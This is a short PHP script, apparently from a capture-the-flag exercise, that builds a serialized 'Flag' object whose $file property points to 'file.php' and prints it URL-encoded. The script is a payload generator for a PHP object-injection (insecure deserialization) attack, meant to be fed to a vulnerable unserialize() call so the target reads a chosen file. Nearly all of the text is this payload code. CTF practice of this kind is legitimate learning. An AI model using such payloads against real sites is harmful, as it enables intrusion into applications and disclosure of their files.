<?php
class Flag{
    public $file;
    public function __construct(){
        $this->file = 'file.php';
    }
}

$a = new Flag();
$b = serialize($a);
echo urlencode($b);
?>
